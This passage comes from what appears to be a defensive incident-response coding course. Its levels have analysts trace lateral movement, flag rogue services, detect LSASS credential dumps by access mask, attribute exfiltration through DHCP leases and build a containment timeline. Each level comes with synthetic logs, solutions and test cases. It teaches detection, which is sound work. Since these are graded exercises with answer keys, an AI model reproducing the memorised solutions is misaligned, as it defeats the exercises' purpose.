while ((found >= 0)) && [[ " ${chain[*]} " != *" $found "* ]]; do
  chain+=("$found")
  find "$host" "${ppids[found]}" "${times[found]}"
done

for ((k = ${#chain[@]} - 1; k >= 0; k--)); do
  i=${chain[k]}
  echo "${times[i]} ${hosts[i]} ${images[i]} ${pids[i]}"
done
```

```powershell solution
$time, $hostName, $procId = (Get-Content alert.txt) -split " "
$rows = @(Import-Csv edr.csv)

function Find-Process($hostName, $procId, $latest) {
    $match = $null
    foreach ($row in $rows) {
        if ($row.host -eq $hostName -and $row.pid -eq $procId -and $row.time -le $latest) { $match = $row }
    }
    $match
}

$chain = New-Object System.Collections.Generic.List[object]
$node = Find-Process $hostName $procId $time
while ($node -and -not $chain.Contains($node)) {
    $chain.Add($node)
    $node = Find-Process $hostName $node.ppid $node.time
}

for ($k = $chain.Count - 1; $k -ge 0; $k--) {
    $row = $chain[$k]
    "$($row.time) $($row.host) $($row.image) $($row.pid)"
}
```

## hints

- Write one function: given a host, a pid and a time, return the latest matching row at or before that time.
- Start with the alert's own row, then keep looking up its `ppid` with the time of the row you are on.
- Stop when nothing matches. Collect the rows as you climb, then print them in reverse.
- A process whose parent is itself would loop for ever. Stop if you meet a row you already have.

## debrief

Reading `ppid` alone gives `notepad.exe` as the parent of `cmd.exe`, which sends the whole investigation the wrong way. Email client, then Office, then a shell, then `rundll32` from a public folder: a classic phishing chain. Tier 1 had the right instinct to escalate.

## check

- case main: the EDR alert on WS-14
- case reuse: a busy server where every ID has been reused

@@@ level iv-14
title: Where did they go?
lang: any
act: 3
carry: evidence/reached.txt
finding: From WS-14 the attacker reached four more hosts, ending at the database server.
concepts: lateral movement, graphs, time order
read: windows-events, windows-accounts, python-collections, bash-arrays, ps-collections

## brief

**08:55.** The attacker had `WS-14` from the last line of `evidence/chain.txt`. Did they leave it?

`logons.csv` holds successful logons (event 4624) in time order. Only **network** (type 3) and **remote desktop** (type 10) logons count as movement.

A host is reached when a counted logon comes **from** a reached host, **at or after** the time that host was reached. Movement cannot go back in time: a logon from `FS-01` before the attacker got there means nothing.

For each newly reached host, in the order reached, print:

```text
08:31:10 FS-01 j.ortiz from WS-14
```

## files

```file logons.csv
time,source,target,account,type
07:40:00,WS-14,FS-01,j.ortiz,3
07:50:00,WS-14,WS-14,j.ortiz,2
08:20:15,WS-31,WS-14,helpdesk,10
08:25:00,FS-01,WS-31,j.ortiz,3
08:31:10,WS-14,FS-01,j.ortiz,3
08:44:02,WS-14,WS-22,svc-backup,3
08:47:30,WS-40,DC-01,admin.k,3
08:52:19,FS-01,WS-14,j.ortiz,3
09:05:44,WS-22,DC-01,svc-backup,10
09:10:00,WS-22,SQL-02,svc-backup,5
09:20:31,DC-01,SQL-02,admin.k,3
```

```file evidence/chain.txt case=edge
09:00:00 B rundll32.exe 10
```

```file logons.csv case=edge
time,source,target,account,type
08:59:59,B,A,x,3
09:00:00,B,C,y,3
09:00:00,C,D,z,10
09:01:00,C,B,y,3
09:02:00,E,A,w,3
09:03:00,D,E,z,2
09:04:00,D,E,z,3
```

## starter

```python starter
import csv

with open("evidence/chain.txt") as f:
    time, host, *rest = f.read().splitlines()[-1].split()

reached = {host: time}   # host -> when the attacker got there
```

```bash starter
#!/bin/bash
read -r time host _ < <(tail -n 1 evidence/chain.txt)

declare -A reached=([$host]=$time)   # host -> when the attacker got there
```

```powershell starter
$time, $hostName, $rest = (@(Get-Content evidence/chain.txt)[-1]) -split " "

$reached = @{ $hostName = $time }   # host -> when the attacker got there
```

## solution

```python solution
import csv

with open("evidence/chain.txt") as f:
    time, host, *rest = f.read().splitlines()[-1].split()

reached = {host: time}

with open("logons.csv", newline="") as f:
    for row in csv.DictReader(f):
        source, target = row["source"], row["target"]
        if row["type"] not in ("3", "10") or source not in reached or target in reached:
            continue
        if row["time"] >= reached[source]:
            reached[target] = row["time"]
            print(row["time"], target, row["account"], "from", source)
```

```bash solution
#!/bin/bash
read -r time host _ < <(tail -n 1 evidence/chain.txt)

declare -A reached=([$host]=$time)

while IFS=, read -r t source target account type; do
  [[ $type == 3 || $type == 10 ]] || continue
  [[ -n ${reached[$source]} && -z ${reached[$target]} ]] || continue
  if [[ ! $t < ${reached[$source]} ]]; then
    reached[$target]=$t
    echo "$t $target $account from $source"
  fi
done < logons.csv
```

```powershell solution
$time, $hostName, $rest = (@(Get-Content evidence/chain.txt)[-1]) -split " "

$reached = @{ $hostName = $time }

foreach ($row in Import-Csv logons.csv) {
    if ($row.type -notin "3", "10") { continue }
    if (-not $reached.ContainsKey($row.source) -or $reached.ContainsKey($row.target)) { continue }
    if ($row.time -ge $reached[$row.source]) {
        $reached[$row.target] = $row.time
        "$($row.time) $($row.target) $($row.account) from $($row.source)"
    }
}
```

## hints

- Keep a dictionary of reached hosts and the time each was reached. Start it with the host from the alert.
- The log is in time order, so one pass is enough: by the time you read a logon, every earlier move is already known.
- Skip a logon unless its type is 3 or 10, its source is reached, its target is not, and its time is not before the source's.

## debrief

`helpdesk` logging on to `WS-14` is traffic **into** a compromised host, which matters later but is not the attacker moving. Following time order is what stops `FS-01`'s 08:25 logon from dragging `WS-31` into scope. In a real case you would still check `WS-31`, but with lower priority.

## check

- case main: Monday morning's logons
- case edge: equal times, a move back, and a console logon

@@@ level iv-15
title: Left behind
lang: any
act: 3
carry: evidence/persistence.txt
finding: The attacker installed a new service on three of the five hosts.
concepts: persistence, baselines, normalising paths
read: windows-persistence, windows-services, python-strings, bash-strings, ps-strings

## brief

**09:40.** Attackers rarely leave without a way back in. A common one on Windows is a new service (event 7045).

`services.log` lists new services as `time|host|name|path`. `baseline.txt` lists the service paths your estate is meant to have.

The same path can be written many ways. Before you compare, **normalise** both sides:

1. Remove any `"` marks
2. Make it lower case
3. Replace `%systemroot%` with `c:\windows`

Look only at compromised hosts: the host in `evidence/chain.txt` and every host in `evidence/reached.txt`. Print each service whose normalised path is not in the baseline, in time order, with the normalised path:

```text
08:16:40 WS-14 UpdaterSvc c:\users\public\upd.exe
```

## files

```file baseline.txt
C:\Windows\System32\lsass.exe
"C:\Program Files\Backup\agent.exe"
C:\Program Files\Microsoft SQL Server\sqlservr.exe
%SystemRoot%\System32\svchost.exe -k netsvcs
```

```file services.log
06:00:00|DC-01|Netlogon|%SystemRoot%\System32\lsass.exe
08:16:40|WS-14|UpdaterSvc|"C:\Users\Public\upd.exe"
08:50:12|WS-22|BackupAgent|"C:\Program Files\Backup\agent.exe"
09:07:03|DC-01|WinSvcHost|C:\Windows\Temp\svch0st.exe
09:12:00|WS-31|PSEXESVC|C:\Windows\PSEXESVC.exe
09:25:00|SQL-02|MSSQLSERVER|"C:\PROGRAM FILES\Microsoft SQL Server\sqlservr.exe"
09:26:10|SQL-02|SQLHelper|%SystemRoot%\Temp\sqlh.exe
09:27:00|FS-01|Schedule|%SYSTEMROOT%\system32\svchost.exe -k netsvcs
```

```file evidence/reached.txt case=other
10:00:00 H2 x from H1
```

```file evidence/chain.txt case=other
09:00:00 H1 rundll32.exe 10
```

```file services.log case=other
08:00:00|H1|Old|C:\Odd\old.exe
09:30:00|H2|Good|%systemroot%\System32\SVCHOST.EXE -k netsvcs
09:31:00|H3|Elsewhere|C:\Temp\x.exe
09:32:00|H2|Spaces|"C:\Program Files\Backup\agent.exe -quiet"
```

## starter

```python starter
def normalise(path):
    return path   # remove quotes, lower case, expand %systemroot%

with open("baseline.txt") as f:
    known = {normalise(line.strip()) for line in f}
```

```bash starter
#!/bin/bash
normalise() {
  local path=$1
  # remove quotes, lower case, expand %systemroot%
  echo "$path"
}

declare -A known
while read -r line; do
  known["$(normalise "$line")"]=1
done < baseline.txt
```

```powershell starter
function Get-Normalised($path) {
    $path   # remove quotes, lower case, expand %systemroot%
}

$known = Get-Content baseline.txt | ForEach-Object { Get-Normalised $_ }
```

## solution

```python solution
def normalise(path):
    return path.replace('"', "").lower().replace("%systemroot%", "c:\\windows")

with open("baseline.txt") as f:
    known = {normalise(line.strip()) for line in f}

with open("evidence/chain.txt") as f:
    hosts = {f.read().splitlines()[-1].split()[1]}
with open("evidence/reached.txt") as f:
    hosts |= {line.split()[1] for line in f if line.strip()}

with open("services.log") as f:
    for line in f:
        time, host, name, path = line.rstrip("\n").split("|")
        path = normalise(path)
        if host in hosts and path not in known:
            print(time, host, name, path)
```

```bash solution
#!/bin/bash
normalise() {
  local path=${1//\"/}
  local root='c:\windows'
  path=${path,,}
  echo "${path//\%systemroot\%/$root}"
}

declare -A known hosts
while read -r line; do
  known["$(normalise "$line")"]=1
done < baseline.txt

read -r _ first _ < <(tail -n 1 evidence/chain.txt)
hosts[$first]=1
while read -r _ host _; do
  [[ -n $host ]] && hosts[$host]=1
done < evidence/reached.txt

while IFS='|' read -r time host name path; do
  path=$(normalise "$path")
  if [[ -n ${hosts[$host]} && -z ${known[$path]} ]]; then
    echo "$time $host $name $path"
  fi
done < services.log
```

```powershell solution
function Get-Normalised($path) {
    $path.Replace('"', "").ToLower().Replace("%systemroot%", "c:\windows")
}

$known = Get-Content baseline.txt | ForEach-Object { Get-Normalised $_ }

$hosts = @((((Get-Content evidence/chain.txt) | Select-Object -Last 1) -split " ")[1])
$hosts += Get-Content evidence/reached.txt | Where-Object { $_ } | ForEach-Object { ($_ -split " ")[1] }

foreach ($line in Get-Content services.log) {
    $time, $hostName, $name, $path = $line -split "\|"
    $path = Get-Normalised $path
    if ($hosts -contains $hostName -and $known -notcontains $path) {
        "$time $hostName $name $path"
    }
}
```

## hints

- Normalise in the order given: quotes, then lower case, then `%systemroot%`. Lower case first is what lets the last step catch `%SYSTEMROOT%`.
- Run the baseline through the same function, so both sides are written the same way.
- Build the set of compromised hosts from the two evidence files first.

## debrief

`svch0st.exe` with a zero, in `Temp`, on a domain controller: hard to miss once the noise is gone. Without normalising, half the estate's real services would have been flagged as well, and the one that matters would sit in a list of twenty. A clean baseline is one of the most useful things a SOC can own.

## check

- case main: services from Monday morning
- case other: a different pair of hosts, and a path with arguments

@@@ level iv-16
title: Keys to the kingdom
lang: any
act: 3
carry: evidence/dumps.txt
finding: LSASS was read on WS-14 and DC-01, so three accounts must be treated as stolen.
concepts: credential theft, bitmasks, Sysmon
read: windows-credentials, bash-arithmetic, python-basics, ps-basics

## brief

**10:05.** A domain controller is involved, so the question every manager will ask: were passwords stolen?

Windows keeps sign-in secrets in the memory of `lsass.exe`. Sysmon event 10 records one process opening another, with a hex **access mask**. A process that can read lsass memory has the `0x10` bit set. Use a bitwise AND to test it.

`sysmon.log` is `time|host|source|target|access`. A **dump** is a line where:

- the target's file name is `lsass.exe`, in any capitals
- the access mask has the `0x10` bit
- the source's file name is not in `allow.txt` (also in any capitals)

Print each dump as `time host source-file-name`. Then work out who to reset: every account in `logons.csv` that logged on **to** a dumped host **before** its dump, of any logon type. Finish with one line:

```text
reset: a.one, b.two
```

## files

```file allow.txt
MsMpEng.exe
CSFalconService.exe
```

```file sysmon.log
07:30:00|WS-14|C:\ProgramData\Microsoft\Windows Defender\MsMpEng.exe|C:\Windows\System32\lsass.exe|0x1010
08:18:22|WS-14|C:\Windows\System32\rundll32.exe|C:\Windows\system32\LSASS.EXE|0x1010
09:08:15|DC-01|C:\Windows\Temp\svch0st.exe|C:\Windows\System32\lsass.exe|0x1410
09:30:00|SQL-02|C:\Windows\System32\taskmgr.exe|C:\Windows\System32\lsass.exe|0x1000
09:31:00|WS-22|C:\Windows\Temp\x.exe|C:\Windows\System32\svchost.exe|0x1fffff
09:33:00|FS-01|C:\Program Files\CrowdStrike\csfalconservice.exe|C:\Windows\System32\lsass.exe|0x1fffff
```

```file logons.csv
time,source,target,account,type
07:40:00,WS-14,FS-01,j.ortiz,3
07:50:00,WS-14,WS-14,j.ortiz,2
08:20:15,WS-31,WS-14,helpdesk,10
08:31:10,WS-14,FS-01,j.ortiz,3
08:44:02,WS-14,WS-22,svc-backup,3
08:47:30,WS-40,DC-01,admin.k,3
09:05:44,WS-22,DC-01,svc-backup,10
09:20:31,DC-01,SQL-02,admin.k,3
```

```file sysmon.log case=masks
08:00:00|H1|C:\a\one.exe|C:\Windows\System32\lsass.exe|0x10
08:01:00|H1|C:\a\two.exe|C:\Windows\System32\lsass.exe|0x1F
08:02:00|H2|C:\a\three.exe|C:\Windows\System32\lsass.exe|0x20
08:03:00|H2|C:\a\fake-lsass.exe|C:\Windows\System32\notlsass.exe|0x10
08:04:00|H3|C:\a\MSMPENG.EXE|C:\Windows\System32\lsass.exe|0x10
```

```file logons.csv case=masks
time,source,target,account,type
07:00:00,X,H1,zed,3
07:30:00,X,H1,amy,5
07:59:59,H1,H1,bob,2
08:00:00,X,H1,cy,3
08:00:30,X,H2,dee,3
```

## starter

```python starter
print(int("0x1410", 16) & 0x10)   # not 0 means the bit is set; remove this line

with open("allow.txt") as f:
    allowed = {line.strip().lower() for line in f if line.strip()}
```

```bash starter
#!/bin/bash
echo $(( 0x1410 & 0x10 ))   # not 0 means the bit is set; remove this line

declare -A allowed
while read -r name; do
  [[ -n $name ]] && allowed[${name,,}]=1
done < allow.txt
```

```powershell starter
[int]"0x1410" -band 0x10   # not 0 means the bit is set; remove this line

$allowed = Get-Content allow.txt | Where-Object { $_ } | ForEach-Object { $_.ToLower() }
```

## solution

```python solution
import csv

with open("allow.txt") as f:
    allowed = {line.strip().lower() for line in f if line.strip()}

dumps = {}
with open("sysmon.log") as f:
    for line in f:
        time, host, source, target, access = line.rstrip("\n").split("|")
        source_name = source.split("\\")[-1]
        if target.split("\\")[-1].lower() != "lsass.exe" or source_name.lower() in allowed:
            continue
        if int(access, 16) & 0x10:
            print(time, host, source_name)
            dumps.setdefault(host, time)

accounts = set()
with open("logons.csv", newline="") as f:
    for row in csv.DictReader(f):
        if row["target"] in dumps and row["time"] < dumps[row["target"]]:
            accounts.add(row["account"])

print("reset:", ", ".join(sorted(accounts)))
```

```bash solution
#!/bin/bash
declare -A allowed dumps accounts
while read -r name; do
  [[ -n $name ]] && allowed[${name,,}]=1
done < allow.txt

while IFS='|' read -r time host source target access; do
  name=${source##*\\}
  target=${target##*\\}
  [[ ${target,,} == lsass.exe && -z ${allowed[${name,,}]} ]] || continue
  if (( access & 0x10 )); then
    echo "$time $host $name"
    [[ -z ${dumps[$host]} ]] && dumps[$host]=$time
  fi
done < sysmon.log

while IFS=, read -r time source target account type; do
  [[ -n ${dumps[$target]} && $time < ${dumps[$target]} ]] && accounts[$account]=1
done < logons.csv

list=$(printf '%s\n' "${!accounts[@]}" | sort | paste -sd, - | sed 's/,/, /g')
echo "reset: $list"
```

```powershell solution
$allowed = Get-Content allow.txt | Where-Object { $_ } | ForEach-Object { $_.ToLower() }

$dumps = @{}
foreach ($line in Get-Content sysmon.log) {
    $time, $hostName, $source, $target, $access = $line -split "\|"
    $name = ($source -split "\\")[-1]
    if (($target -split "\\")[-1] -ne "lsass.exe" -or $allowed -contains $name.ToLower()) { continue }
    if ([int]$access -band 0x10) {
        "$time $hostName $name"
        if (-not $dumps.ContainsKey($hostName)) { $dumps[$hostName] = $time }
    }
}

$accounts = Import-Csv logons.csv |
    Where-Object { $dumps.ContainsKey($_.target) -and $_.time -lt $dumps[$_.target] } |
    ForEach-Object { $_.account } |
    Sort-Object -Unique
"reset: $($accounts -join ', ')"
```

## hints

- Split each path on `\` and keep the last part to get the file name.
- `0x1010 & 0x10` is `0x10`, and `0x1000 & 0x10` is `0`. Any result that is not zero means the bit is set.
- Remember the time of each host's first dump. Then one pass over `logons.csv` finds the accounts.
- Sort the accounts and join them with `", "`.

## debrief

`0x1010` is the mask Mimikatz-style tools ask for, and Defender asks for it too: that is why there is an allow list. `helpdesk` logged on to `WS-14` two minutes after the dump, so its password was not in memory then. It was very likely taken later, though, so a careful team resets it as well. Being able to say what is certain and what is likely is the tier 3 skill.

## check

- case main: Monday's Sysmon and logons
- case masks: bit tests, a near miss on the name, and an allow list in capitals

@@@ level iv-17
title: Out the door
lang: any
act: 3
carry: evidence/exfil.txt
finding: Two hosts sent 290 MB to one outside address, once the DHCP leases were taken into account.
concepts: exfiltration, DHCP, aggregation
read: networking-ranges, python-collections, bash-awk, ps-pipeline

## brief

**10:40.** Legal want to know if data left the building. The firewall log only has IP addresses, and the office uses **DHCP**, so an address can move from one machine to another during the day.

`dhcp.log` lists leases as `time ip host`. An address belongs to the host with the **latest lease for it at or before** the time of the connection.

`firewall.csv` lists outbound connections. Treat any destination that does not start with `10.` as outside. For each host and outside destination, add up the bytes and turn them into whole megabytes (1 MB is 1,000,000 bytes, rounded down).

Print every pair with **at least 100 MB** as `host destination MB`, largest first, then by host.

## files

```file dhcp.log
06:00:00 10.0.4.21 WS-14
06:00:00 10.0.4.35 WS-22
06:00:00 10.0.1.10 FS-01
06:00:00 10.0.1.5 DC-01
06:00:00 10.0.1.20 SQL-02
09:00:00 10.0.4.35 WS-31
09:00:00 10.0.4.52 WS-22
```

```file firewall.csv
time,src,dst,port,bytes
08:40:00,10.0.4.21,198.51.100.23,443,1200000
08:55:00,10.0.4.35,203.0.113.50,443,60000000
09:30:00,10.0.4.35,203.0.113.50,443,70000000
09:35:10,10.0.1.10,203.0.113.50,443,90000000
09:41:02,10.0.1.10,203.0.113.50,443,85000000
09:45:00,10.0.1.20,192.0.2.80,443,30000000
09:50:00,10.0.4.52,203.0.113.50,443,55000000
09:52:00,10.0.1.20,10.0.1.10,445,400000000
```

```file dhcp.log case=edge
08:00:00 10.9.9.9 A
09:00:00 10.9.9.9 B
```

```file firewall.csv case=edge
time,src,dst,port,bytes
08:59:59,10.9.9.9,203.0.113.7,443,99999999
09:00:00,10.9.9.9,203.0.113.7,443,100000000
09:01:00,10.9.9.9,203.0.113.7,443,99999999
09:02:00,10.9.9.9,110.0.0.1,443,200000000
09:03:00,10.9.9.9,10.0.0.1,443,300000000
07:59:00,10.9.9.9,203.0.113.7,443,500000000
```

## starter

```python starter
import csv

leases = []
with open("dhcp.log") as f:
    for line in f:
        time, ip, host = line.split()
        leases.append((time, ip, host))
```

```bash starter
#!/bin/bash
n=0
while read -r time ip host; do
  ltimes[n]=$time lips[n]=$ip lhosts[n]=$host
  n=$((n + 1))
done < dhcp.log
```

```powershell starter
$leases = Get-Content dhcp.log | ForEach-Object {
    $time, $ip, $hostName = $_ -split " "
    [pscustomobject]@{ time = $time; ip = $ip; host = $hostName }
}
```

## solution

```python solution
import csv
from collections import Counter

leases = []
with open("dhcp.log") as f:
    for line in f:
        time, ip, host = line.split()
        leases.append((time, ip, host))

def owner(ip, at):
    found = None
    for time, lease_ip, host in leases:
        if lease_ip == ip and time <= at and (found is None or time >= found[0]):
            found = (time, host)
    return found and found[1]

sent = Counter()
with open("firewall.csv", newline="") as f:
    for row in csv.DictReader(f):
        host = owner(row["src"], row["time"])
        if host and not row["dst"].startswith("10."):
            sent[host, row["dst"]] += int(row["bytes"])

totals = [(host, dst, total // 1_000_000) for (host, dst), total in sent.items()]
for host, dst, mb in sorted(totals, key=lambda t: (-t[2], t[0])):
    if mb >= 100:
        print(host, dst, mb)
```

```bash solution
#!/bin/bash
n=0
while read -r time ip host; do
  ltimes[n]=$time lips[n]=$ip lhosts[n]=$host
  n=$((n + 1))
done < dhcp.log

owner() {   # sets found_host to the owner of $1 at $2
  found_host="" found_time=""
  for ((i = 0; i < n; i++)); do
    if [[ ${lips[i]} == "$1" && ! ${ltimes[i]} > $2 && ! ${ltimes[i]} < $found_time ]]; then
      found_host=${lhosts[i]} found_time=${ltimes[i]}
    fi
  done
}

declare -A sent
while IFS=, read -r time src dst port bytes; do
  [[ $time == time || $dst == 10.* ]] && continue
  owner "$src" "$time"
  [[ -n $found_host ]] || continue
  sent["$found_host $dst"]=$(( ${sent["$found_host $dst"]:-0} + bytes ))
done < firewall.csv

for key in "${!sent[@]}"; do
  mb=$(( sent[$key] / 1000000 ))
  ((mb >= 100)) && echo "$key $mb"
done | sort -k3,3nr -k1,1
```

```powershell solution
$leases = Get-Content dhcp.log | ForEach-Object {
    $time, $ip, $hostName = $_ -split " "
    [pscustomobject]@{ time = $time; ip = $ip; host = $hostName }
}

function Get-Owner($ip, $at) {
    $found = $null
    foreach ($lease in $leases) {
        if ($lease.ip -eq $ip -and $lease.time -le $at -and (-not $found -or $lease.time -ge $found.time)) { $found = $lease }
    }
    if ($found) { $found.host }
}

$sent = @{}
foreach ($row in Import-Csv firewall.csv) {
    if ($row.dst.StartsWith("10.")) { continue }
    $hostName = Get-Owner $row.src $row.time
    if (-not $hostName) { continue }
    $sent["$hostName $($row.dst)"] += [long]$row.bytes
}

$sent.GetEnumerator() |
    ForEach-Object { [pscustomobject]@{ pair = $_.Name; mb = [math]::Floor($_.Value / 1000000) } } |
    Where-Object { $_.mb -ge 100 } |
    Sort-Object @{ Expression = "mb"; Descending = $true }, pair |
    ForEach-Object { "$($_.pair) $($_.mb)" }
```

## hints

- Write a function that takes an address and a time and returns the host that held it then, or nothing.
- Add up bytes per host and destination before you convert to megabytes. Rounding each connection first gives a different answer.
- `110.0.0.1` starts with `1` and `10`, but not with `10.`. Keep the full stop.

## debrief

Without the leases, `WS-22` would carry `WS-31`'s 70 MB, and `WS-31` would never be looked at. Someone in Legal would then be told the wrong thing with confidence. Map addresses to machines at the moment of the connection, never with today's table.

## check

- case main: Monday's firewall log
- case edge: a lease change to the second, a line at exactly 100 MB, and look-alike addresses

@@@ level iv-18
title: The containment call
lang: any
act: 3
difficulty: boss
finding: Case closed.
concepts: timelines, reporting, everything from the case
read: python-datetime, bash-arithmetic, ps-dates

## brief

**11:30.** The incident manager has ten minutes before the call. They need one page: what happened, for how long, and what to do now. Every answer is in your evidence files.

Build a timeline from four of them, sorted by time:

| File | Line to print |
| --- | --- |
| `chain.txt`, last line only | `TIME HOST first execution` |
| `reached.txt`, every line | `TIME HOST lateral movement as ACCOUNT` |
| `persistence.txt`, every line | `TIME HOST service NAME` |
| `dumps.txt`, every line but `reset:` | `TIME HOST credential dump` |

Then print four summary lines:

- `dwell:` the time from the first to the last timeline event, as `1h 05m`, minutes rounded down
- `isolate:` every host in the timeline or in `exfil.txt`
- `reset:` every account on the `reset:` line or used for lateral movement
- `block:` every destination in `exfil.txt`

Each list is sorted and joined with `", "`. A list with nothing in it prints `none`.

## files

```file evidence/chain.txt case=quiet
07:00:00 WS-9 explorer.exe 100
07:58:30 WS-9 mshta.exe 220
```

```file evidence/reached.txt case=quiet nonl

```

```file evidence/persistence.txt case=quiet nonl

```

```file evidence/dumps.txt case=quiet
reset: 
```

```file evidence/exfil.txt case=quiet nonl

```

```file evidence/chain.txt case=long
08:00:00 A cmd.exe 1
```

```file evidence/reached.txt case=long
10:15:00 B y from A
09:00:00 C x from A
```

```file evidence/persistence.txt case=long
09:30:00 C Svc c:\temp\s.exe
```

```file evidence/dumps.txt case=long
09:45:00 C x.exe
reset: z
```

```file evidence/exfil.txt case=long
D 198.51.100.9 300
B 203.0.113.50 120
B 198.51.100.9 110
```

## starter

```python starter
def read_lines(path):
    with open(path) as f:
        return [line.split() for line in f if line.strip()]

events = []   # (time, text)
```

```bash starter
#!/bin/bash
events=()   # each one "TIME HOST what happened"
```

```powershell starter
$events = New-Object System.Collections.Generic.List[string]   # each one "TIME HOST what happened"
```

## solution

```python solution
def read_lines(path):
    with open(path) as f:
        return [line.split() for line in f if line.strip()]

def seconds(time):
    h, m, s = map(int, time.split(":"))
    return h * 3600 + m * 60 + s

def listed(items):
    return ", ".join(sorted(items)) or "none"

events = []
hosts, accounts, blocks = set(), set(), set()

time, host, *rest = read_lines("evidence/chain.txt")[-1]
events.append((time, f"{host} first execution"))

for time, host, account, *rest in read_lines("evidence/reached.txt"):
    events.append((time, f"{host} lateral movement as {account}"))
    accounts.add(account)

for time, host, name, *rest in read_lines("evidence/persistence.txt"):
    events.append((time, f"{host} service {name}"))

for fields in read_lines("evidence/dumps.txt"):
    if fields[0] == "reset:":
        accounts.update(name.strip(",") for name in fields[1:])
    else:
        events.append((fields[0], f"{fields[1]} credential dump"))

for host, dst, mb in read_lines("evidence/exfil.txt"):
    hosts.add(host)
    blocks.add(dst)

events.sort()
for time, text in events:
    print(time, text)
    hosts.add(text.split()[0])

dwell = seconds(events[-1][0]) - seconds(events[0][0])
print(f"dwell: {dwell // 3600}h {dwell % 3600 // 60:02d}m")
print("isolate:", listed(hosts))
print("reset:", listed(accounts))
print("block:", listed(blocks))
```

```bash solution
#!/bin/bash
declare -A hosts accounts blocks
events=()

seconds() {
  local h m s
  IFS=: read -r h m s <<< "$1"
  echo $(( 10#$h * 3600 + 10#$m * 60 + 10#$s ))
}

listed() {   # the keys of the named array, sorted, or none
  local -n items=$1
  local text
  text=$(printf '%s\n' "${!items[@]}" | sort | paste -sd, - | sed 's/,/, /g')
  echo "${text:-none}"
}

read -r time host _ < <(tail -n 1 evidence/chain.txt)
events+=("$time $host first execution")

while read -r time host account _; do
  [[ -n $time ]] || continue
  events+=("$time $host lateral movement as $account")
  accounts[$account]=1
done < evidence/reached.txt

while read -r time host name _; do
  [[ -n $time ]] && events+=("$time $host service $name")
done < evidence/persistence.txt

while read -r first second rest; do
  if [[ $first == reset: ]]; then
    for name in $second $rest; do
      accounts[${name%,}]=1
    done
  elif [[ -n $first ]]; then
    events+=("$first $second credential dump")
  fi
done < evidence/dumps.txt

while read -r host dst _; do
  [[ -n $host ]] || continue
  hosts[$host]=1
  blocks[$dst]=1
done < evidence/exfil.txt

mapfile -t sorted < <(printf '%s\n' "${events[@]}" | sort)
for event in "${sorted[@]}"; do
  echo "$event"
  read -r _ host _ <<< "$event"
  hosts[$host]=1
done

dwell=$(( $(seconds "${sorted[-1]%% *}") - $(seconds "${sorted[0]%% *}") ))
printf 'dwell: %dh %02dm\n' $((dwell / 3600)) $((dwell % 3600 / 60))
echo "isolate: $(listed hosts)"
echo "reset: $(listed accounts)"
echo "block: $(listed blocks)"
```

```powershell solution
function Get-Lines($path) {
    Get-Content $path | Where-Object { $_.Trim() }
}

function Join-Sorted($items) {
    $sorted = @($items | Sort-Object -Unique)
    if ($sorted.Count) { $sorted -join ", " } else { "none" }
}

$events = New-Object System.Collections.Generic.List[string]
$hosts = @()
$accounts = @()
$blocks = @()

$last = @(Get-Lines evidence/chain.txt)[-1] -split " "
$events.Add("$($last[0]) $($last[1]) first execution")

foreach ($line in Get-Lines evidence/reached.txt) {
    $f = $line -split " "
    $events.Add("$($f[0]) $($f[1]) lateral movement as $($f[2])")
    $accounts += $f[2]
}

foreach ($line in Get-Lines evidence/persistence.txt) {
    $f = $line -split " "
    $events.Add("$($f[0]) $($f[1]) service $($f[2])")
}

foreach ($line in Get-Lines evidence/dumps.txt) {
    $f = $line -split " "
    if ($f[0] -eq "reset:") {
        $accounts += $f | Select-Object -Skip 1 | Where-Object { $_ } | ForEach-Object { $_.TrimEnd(",") }
    } else {
        $events.Add("$($f[0]) $($f[1]) credential dump")
    }
}

foreach ($line in Get-Lines evidence/exfil.txt) {
    $f = $line -split " "
    $hosts += $f[0]
    $blocks += $f[1]
}

$sorted = @($events | Sort-Object)
foreach ($event in $sorted) {
    $event
    $hosts += ($event -split " ")[1]
}

$dwell = [timespan](($sorted[-1] -split " ")[0]) - [timespan](($sorted[0] -split " ")[0])
"dwell: {0}h {1:00}m" -f [math]::Floor($dwell.TotalHours), $dwell.Minutes
"isolate: $(Join-Sorted $hosts)"
"reset: $(Join-Sorted $accounts)"
"block: $(Join-Sorted $blocks)"
```

## hints

- Put every event into one list as text that starts with the time. Sorting the text then sorts by time, because the times are all `HH:MM:SS`.
- Turn a time into seconds with `h * 3600 + m * 60 + s` before you subtract.
- The `reset:` line is a list of names, not an event. Split it, and drop the comma from the end of each name.
- Some evidence files may be empty. Skip blank lines, and print `none` for an empty list.

## debrief

From one EDR alert to a containment plan in one morning: patient zero, how far they got, how they planned to come back, which passwords are gone, and what left. The order matters on the call: isolate first, then reset, because resetting a password on a host the attacker still controls just hands them the new one.

## check

- case main: the whole morning, from your own evidence
- case quiet: an attacker who never left the first machine
- case long: more than an hour, out of order, and a host only seen in exfil

@@@ level iv-19
title: Still switched on
lang: any
act: 4
carry: evidence/accounts.txt
finding: Two accounts belonging to j.marsh still worked after they had left.
concepts: joining two files, dates, accounts
read: windows-accounts, python-csv, bash-awk, ps-csv

## brief

**Monday 17 March, 09:15.** A customer has rung Northlight Design. A rival has just offered them the same project, with the same drawings, for less money. Somebody took those drawings.

HR says a few people left this month. Their own accounts were closed on their last day. But some people have **more than one** account.

`leavers.csv` has a name and a last day. `accounts.csv` has every account, its owner and whether it is enabled. Print each account that is still enabled (`yes`) and belongs to somebody whose last day was **before 2025-03-17**, sorted by account:

```text
ACCOUNT OWNER LASTDAY
```

What you print is saved as `evidence/accounts.txt` for the next step.

## files

```file leavers.csv
name,last_day
p.holt,2025-03-07
j.marsh,2025-03-13
s.aziz,2025-03-28
```

```file accounts.csv
account,owner,enabled
j.marsh,j.marsh,no
marsh-admin,j.marsh,yes
p.holt,p.holt,no
s.aziz,s.aziz,yes
render-svc,j.marsh,yes
l.fenn,l.fenn,yes
holt-test,p.holt,no
```

```file leavers.csv case=edge
name,last_day
a.one,2025-03-17
b.two,2025-03-16
c.three,2024-12-31
```

```file accounts.csv case=edge
account,owner,enabled
z-tools,c.three,yes
a.one,a.one,yes
b.two,b.two,yes
b.two2,b.twofold,yes
```

## starter

```python starter
import csv

with open("leavers.csv", newline="") as f:
    leavers = {row["name"]: row["last_day"] for row in csv.DictReader(f)}
```

```bash starter
#!/bin/bash
# awk reads leavers.csv first (NR == FNR), and then accounts.csv.
awk -F, 'NR == FNR { left[$1] = $2; next }' leavers.csv accounts.csv
```

```powershell starter
$leavers = @{}
foreach ($row in Import-Csv leavers.csv) { $leavers[$row.name] = $row.last_day }
```

## solution

```python solution
import csv

with open("leavers.csv", newline="") as f:
